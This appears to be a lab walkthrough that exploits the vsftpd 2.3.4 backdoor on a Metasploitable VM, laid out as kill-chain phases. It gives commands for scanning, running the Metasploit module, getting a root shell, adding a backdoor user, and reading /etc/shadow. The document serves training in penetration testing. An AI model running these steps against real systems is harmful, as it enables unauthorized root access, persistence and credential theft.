# Phase 1: Reconnaissance

The goal is to identify the target's IP address on your local network.

## 1. Identify the Target
Use `netdiscover` or `fping` to find the IP of the Metasploitable VM.

### Command
```bash
sudo netdiscover -r 192.168.1.0/24
```

> Adjust the range to your local subnet.
<img width="940" height="494" alt="image" src="https://github.com/user-attachments/assets/71fe9873-282f-4720-879d-06d8ef1d9d96" />



## 2. Verify Connectivity
Ping the target IP to ensure it is reachable.
<img width="940" height="505" alt="image" src="https://github.com/user-attachments/assets/6227eff5-6a9e-4ab8-9cf5-5ed9ce007f31" />

---

# Phase 2: Weaponization (Scanning & Enumeration)

In this phase, we analyze the target to find "open doors" and select the appropriate exploit.

## 1. Service Scanning
Use Nmap to identify open ports and service versions.

### Command
```bash
nmap -sV -p- [Target_IP]
```

### Observation
You will likely see:
- **Port 21 (FTP)** running:
  - `vsftpd 2.3.4`
 <img width="940" height="446" alt="image" src="https://github.com/user-attachments/assets/2ca70b9e-9af2-45a5-abc8-4ab2cb8a7b59" />


## 2. Vulnerability Research
Search for known exploits for the detected versions.

### Command
```bash
searchsploit vsftpd 2.3.4
```

### Result
A backdoor vulnerability exists for this specific version.
<img width="940" height="208" alt="image" src="https://github.com/user-attachments/assets/7f401164-b307-41cf-9e03-078d18f93fd1" />


---

# Phase 3: Delivery

This involves launching the Metasploit Framework and preparing the exploit module.

## 1. Launch Metasploit

### Command
```bash
msfconsole
```
<img width="940" height="383" alt="image" src="https://github.com/user-attachments/assets/760dd99e-3fba-4d5c-ad17-c0c93eeafd16" />


## 2. Search and Select Module

### Search for the exploit
```bash
search vsftpd
```
<img width="940" height="211" alt="image" src="https://github.com/user-attachments/assets/7647fb28-6458-4516-b72f-81726808476d" />

### Select the exploit module
```bash
use exploit/unix/ftp/vsftpd_234_backdoor
```
<img width="940" height="234" alt="image" src="https://github.com/user-attachments/assets/ab55af16-c439-4737-abb7-13d6eac1ece0" />

## 3. Configure Parameters

### Set the target IP
```bash
set RHOSTS [Target_IP]
```

> The remote host/target.

### Set your Kali IP
```bash
set LHOST [Your_Kali_IP]
```

> Your local machine for the callback.
<img width="940" height="31" alt="image" src="https://github.com/user-attachments/assets/19587dbf-a165-4b80-91c0-0f6a503ae211" />

---

# Phase 4: Exploitation

This is the moment the exploit is executed to gain unauthorized access.

## 1. Execute the Exploit

### Command
```bash
exploit
```

or

```bash
run
```
<img width="940" height="325" alt="image" src="https://github.com/user-attachments/assets/e0c88dbc-98ef-429a-a61e-3faea1ef32d2" />

## 2. Verification
If successful, Metasploit will open a Command Shell session.

## 3. Check Identity

### Command
```bash
whoami
```

### Result
Since the backdoor runs with high privileges, you should see:

```text
root
```
<img width="940" height="231" alt="image" src="https://github.com/user-attachments/assets/c7321bae-4635-44c0-8a57-30893750245f" />

---

# Phase 5: Installation (Maintaining Access)

To ensure access is not lost if the service restarts, you establish a more permanent foothold.

## 1. Upgrade the Shell
Use Python to spawn a more stable TTY shell.

### Command
```bash
python -c 'import pty; pty.spawn("/bin/bash")'
```
<img width="940" height="143" alt="image" src="https://github.com/user-attachments/assets/ec9c891c-2a8d-4566-8107-3c737983bb3d" />

## 2. Establish Persistence
You could add a new user with elevated privileges or upload a PHP web shell if a web server is running.

### Command
```bash
useradd -m hacker && echo "hacker:password123" | chpasswd
```
<img width="940" height="249" alt="image" src="https://github.com/user-attachments/assets/abc51b75-6af4-41d7-a4df-2c8587340121" />

---

# Phase 6: Command & Control (C2)

While often used for remote wide-area attacks, in a local lab this involves using your shell to manipulate the system remotely.

## 1. Remote Execution

Use your established shell to:
- Browse the file system
- View configuration files
- Download additional tools
- Run enumeration scripts from your Kali machine using `wget`

---

# Phase 7: Actions on Objectives

This is the final stage where the attacker fulfills their objective (e.g., data theft).

## 1. Data Exfiltration

Access sensitive files like:
- `/etc/shadow`
- `/etc/passwd`

### Command
```bash
cat /etc/shadow
```
<img width="940" height="394" alt="image" src="https://github.com/user-attachments/assets/49da062f-26ae-4b40-a614-008e48405d03" />
<img width="940" height="421" alt="image" src="https://github.com/user-attachments/assets/597f2954-45e2-4880-99d3-842261ffe0c0" />


## 2. Post-Exploitation Enumeration

Check for:
- Other connected networks
- Sensitive database files
- Opportunities for lateral movement to other machines
